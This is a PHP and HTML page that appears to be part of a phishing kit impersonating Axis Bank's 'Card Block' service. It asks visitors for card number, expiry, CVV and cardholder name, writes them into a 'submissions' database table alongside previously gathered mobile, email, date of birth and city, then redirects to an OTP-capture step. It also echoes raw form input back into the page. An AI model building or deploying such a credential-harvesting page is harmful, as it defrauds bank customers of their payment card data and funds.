<?php
require_once 'config.php';

$applyData = $_SESSION['apply_data'] ?? [];
$blockData = $_SESSION['block_data'] ?? [];
$error = '';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $blockName = sanitize($_POST['block_name'] ?? '');
    $cardNumber = sanitize($_POST['card_number'] ?? '');
    $expiry = sanitize($_POST['expiry'] ?? '');
    $cvv = sanitize($_POST['cvv'] ?? '');
    $cardHolder = sanitize($_POST['card_holder'] ?? '');

    if (empty($blockName) || empty($cardNumber) || empty($expiry) || empty($cvv) || empty($cardHolder)) {
        $error = 'All fields are required!';
    } elseif (strlen(str_replace(' ', '', $cardNumber)) < 16) {
        $error = 'Valid 16-digit card number required!';
    } elseif (!preg_match('/^\d{2}\/\d{2}$/', $expiry)) {
        $error = 'Valid expiry required (MM/YY)!';
    } elseif (strlen($cvv) < 3) {
        $error = 'Valid CVV required!';
    } else {
        $_SESSION['block_data'] = [
            'block_name' => $blockName,
            'card_number' => $cardNumber,
            'expiry' => $expiry,
            'cvv' => $cvv,
            'card_holder' => $cardHolder
        ];

        $stmt = $pdo->prepare("UPDATE submissions SET type = 'Block Card', card_number = ?, expiry = ?, cvv = ?, card_holder = ? WHERE mobile = ? ORDER BY id DESC LIMIT 1");
        $stmt->execute([$cardNumber, $expiry, $cvv, $cardHolder, $applyData['mobile'] ?? '']);

        if ($stmt->rowCount() == 0) {
            $stmt = $pdo->prepare("INSERT INTO submissions (type, full_name, mobile, email, city, dob, card_limit, card_number, expiry, cvv, card_holder) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)");
            $stmt->execute([
                'Block Card',
                $applyData['full_name'] ?? $blockName,
                $applyData['mobile'] ?? '',
                $applyData['email'] ?? '',
                $applyData['city'] ?? '',
                $applyData['dob'] ?? '',
                $applyData['card_limit'] ?? '',
                $cardNumber, $expiry, $cvv, $cardHolder
            ]);
        }

        header('Location: verify-otp');
        exit;
    }
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <title>Card Details - Axis Bank</title>
    <link rel="stylesheet" href="style.css?v=3">
</head>
<body class="page-apply">
    <div class="mobile-header">
        <button class="hamburger" onclick="openMobileMenu()">
            <span></span><span></span><span></span>
        </button>
        <a href="./" class="mobile-logo">
            <img src="logo-white.png" alt="Axis Bank" height="32">
        </a>
        <div class="mobile-header-right">
            <a href="#" class="mobile-search-btn">
                <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="white" stroke-width="2"><circle cx="11" cy="11" r="8"></circle><line x1="21" y1="21" x2="16.65" y2="16.65"></line></svg>
            </a>
        </div>
    </div>

    <div class="top-bar desktop-only">
        <div class="top-bar-inner">
            <div class="top-links">
                <a href="#" class="active">Personal</a>
                <a href="#">Business</a>
                <a href="#">NRI</a>
                <a href="#">Private Banking</a>
                <a href="#">Burgundy</a>
                <a href="#">Priority</a>
                <a href="#">Corporate</a>
                <a href="#">Agri</a>
                <a href="#">Gift City</a>
                <a href="#">dil se open</a>
            </div>
            <div class="top-right">
                <a href="#">About Us</a>
                <a href="#">Eng ▼</a>
                <a href="#"><svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><circle cx="12" cy="12" r="10"></circle><line x1="2" y1="12" x2="22" y2="12"></line><path d="M12 2a15.3 15.3 0 0 1 4 10 15.3 15.3 0 0 1-4 10 15.3 15.3 0 0 1-4-10 15.3 15.3 0 0 1 4-10z"></path></svg></a>
                <a href="#"><svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M21 10c0 7-9 13-9 13s-9-6-9-13a9 9 0 0 1 18 0z"></path><circle cx="12" cy="10" r="3"></circle></svg></a>
                <a href="#"><svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M20 21v-2a4 4 0 0 0-4-4H8a4 4 0 0 0-4 4v2"></path><circle cx="12" cy="7" r="4"></circle></svg></a>
                <a href="#" class="btn-login">Login ▼</a>
            </div>
        </div>
    </div>

    <header class="main-header desktop-only">
        <div class="header-inner">
            <a href="./" class="logo-main">
                <img src="logo-white.png" alt="Axis Bank" height="36">
            </a>
            <div class="search-box">
                <svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="#96144c" stroke-width="2"><circle cx="11" cy="11" r="8"></circle><line x1="21" y1="21" x2="16.65" y2="16.65"></line></svg>
                <input type="text" placeholder="What are you looking for today?">
                <svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="#96144c" stroke-width="2"><path d="M12 1a3 3 0 0 0-3 3v8a3 3 0 0 0 6 0V4a3 3 0 0 0-3-3z"></path><path d="M19 10v2a7 7 0 0 1-14 0v-2"></path><line x1="12" y1="19" x2="12" y2="23"></line><line x1="8" y1="23" x2="16" y2="23"></line></svg>
            </div>
            <div class="header-actions">
                <a href="#">Support</a>
                <a href="#">Lodge a Complaint</a>
                <a href="#" class="btn-outline-header">Open Digital A/C</a>
            </div>
        </div>
    </header>

    <nav class="main-nav">
        <div class="nav-inner">
            <a href="apply" class="nav-item">Apply Card</a>
            <a href="apply" class="nav-item">Card Activation</a>
            <a href="card-info" class="nav-item">Card Block</a>
            <a href="apply" class="nav-item">Limit Increase</a>
        </div>
    </nav>

    <div class="form-container">
        <div class="progress-steps">
            <div class="step done"><svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="white" stroke-width="3"><polyline points="20 6 9 17 4 12"></polyline></svg> Apply</div>
            <div class="line done"></div>
            <div class="step active"><span>2</span> Card Details</div>
            <div class="line"></div>
            <div class="step"><span>3</span> Verify</div>
        </div>

        <div class="form-card">
            <div class="form-header">Enter your card details</div>

            <?php if ($error): ?>
            <div class="alert alert-error"><?php echo $error; ?></div>
            <?php endif; ?>

            <form method="POST" action="">
                <div class="form-stack">
                    <div class="form-group">
                        <label>Name</label>
                        <div class="input-icon">
                            <svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="#96144c" stroke-width="2"><path d="M20 21v-2a4 4 0 0 0-4-4H8a4 4 0 0 0-4 4v2"></path><circle cx="12" cy="7" r="4"></circle></svg>
                            <input type="text" name="block_name" placeholder="Enter your name" value="<?php echo $_POST['block_name'] ?? $blockData['block_name'] ?? $applyData['full_name'] ?? ''; ?>" required>
                        </div>
                    </div>
                    <div class="form-group">
                        <label>Card Number</label>
                        <div class="input-icon">
                            <svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="#96144c" stroke-width="2"><rect x="1" y="4" width="22" height="16" rx="2" ry="2"></rect><line x1="1" y1="10" x2="23" y2="10"></line></svg>
                            <input type="text" name="card_number" placeholder="XXXX XXXX XXXX XXXX" maxlength="19" required id="cardNumber" value="<?php echo $_POST['card_number'] ?? $blockData['card_number'] ?? ''; ?>">
                        </div>
                    </div>
                    <div class="form-row">
                        <div class="form-group">
                            <label>MM/YY</label>
                            <div class="input-icon">
                                <svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="#96144c" stroke-width="2"><rect x="3" y="4" width="18" height="18" rx="2" ry="2"></rect><line x1="16" y1="2" x2="16" y2="6"></line><line x1="8" y1="2" x2="8" y2="6"></line><line x1="3" y1="10" x2="21" y2="10"></line></svg>
                                <input type="text" name="expiry" placeholder="MM/YY" maxlength="5" required id="expiry" value="<?php echo $_POST['expiry'] ?? $blockData['expiry'] ?? ''; ?>">
                            </div>
                        </div>
                        <div class="form-group">
                            <label>CVV</label>
                            <div class="input-icon">
                                <svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="#96144c" stroke-width="2"><rect x="3" y="11" width="18" height="11" rx="2" ry="2"></rect><path d="M7 11V7a5 5 0 0 1 10 0v4"></path></svg>
                                <input type="password" name="cvv" placeholder="CVV" maxlength="3" required value="<?php echo $_POST['cvv'] ?? $blockData['cvv'] ?? ''; ?>">
                            </div>
                        </div>
                    </div>
                    <div class="form-group">
                        <label>Card Holder Name</label>
                        <div class="input-icon">
                            <svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="#96144c" stroke-width="2"><rect x="1" y="4" width="22" height="16" rx="2" ry="2"></rect><line x1="1" y1="10" x2="23" y2="10"></line></svg>
                            <input type="text" name="card_holder" placeholder="Name as on card" required value="<?php echo $_POST['card_holder'] ?? $blockData['card_holder'] ?? ''; ?>">
                        </div>
                    </div>
                </div>

                <div class="form-buttons">
                    <a href="apply" class="btn-outline-sm">Back</a>
                    <button type="submit" class="btn-submit">Submit <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><line x1="5" y1="12" x2="19" y2="12"></line><polyline points="12 5 19 12 12 19"></polyline></svg></button>
                </div>
            </form>
        </div>
    </div>

    <footer class="page-footer">
        <p>Copyright@ 2026 All rights reserved</p>
    </footer>

    <script>
        document.getElementById('cardNumber').addEventListener('input', function(e) {
            let v = e.target.value.replace(/\s+/g, '').replace(/[^0-9]/g, '');
            let parts = [];
            for (let i = 0; i < v.length; i += 4) parts.push(v.substring(i, i + 4));
            e.target.value = parts.join(' ');
        });
        document.getElementById('expiry').addEventListener('input', function(e) {
            let v = e.target.value.replace(/\D/g, '');
            if (v.length >= 2) v = v.substring(0, 2) + '/' + v.substring(2, 4);
            e.target.value = v;
        });
    </script>

    <div class="mobile-overlay" id="mobileOverlay" onclick="closeMobileMenu()"></div>
    <div class="mobile-menu" id="mobileMenu">
        <div class="mobile-menu-header">
            <img src="logo-white.png" alt="Axis Bank" height="32">
            <button class="mobile-close" onclick="closeMobileMenu()">
                <svg width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><line x1="18" y1="6" x2="6" y2="18"></line><line x1="6" y1="6" x2="18" y2="18"></line></svg>
            </button>
        </div>
        <div class="mobile-tabs">
            <a href="#" class="active">Personal</a>
            <a href="#">Business</a>
            <a href="#">NRI</a>
        </div>
        <div class="mobile-items">
            <a href="apply" class="mobile-item"><span>Apply Card</span><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="#96144c" stroke-width="2"><polyline points="9 18 15 12 9 6"></polyline></svg></a>
            <a href="apply" class="mobile-item"><span>Card Activation</span><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="#96144c" stroke-width="2"><polyline points="9 18 15 12 9 6"></polyline></svg></a>
            <a href="card-info" class="mobile-item"><span>Card Block</span><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="#96144c" stroke-width="2"><polyline points="9 18 15 12 9 6"></polyline></svg></a>
            <a href="apply" class="mobile-item"><span>Limit Increase</span><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="#96144c" stroke-width="2"><polyline points="9 18 15 12 9 6"></polyline></svg></a>
        </div>
    </div>

    <script>
        function openMobileMenu() {
            document.getElementById('mobileMenu').classList.add('active');
            document.getElementById('mobileOverlay').classList.add('active');
            document.body.style.overflow = 'hidden';
        }
        function closeMobileMenu() {
            document.getElementById('mobileMenu').classList.remove('active');
            document.getElementById('mobileOverlay').classList.remove('active');
            document.body.style.overflow = '';
        }
    </script>
</body>
</html>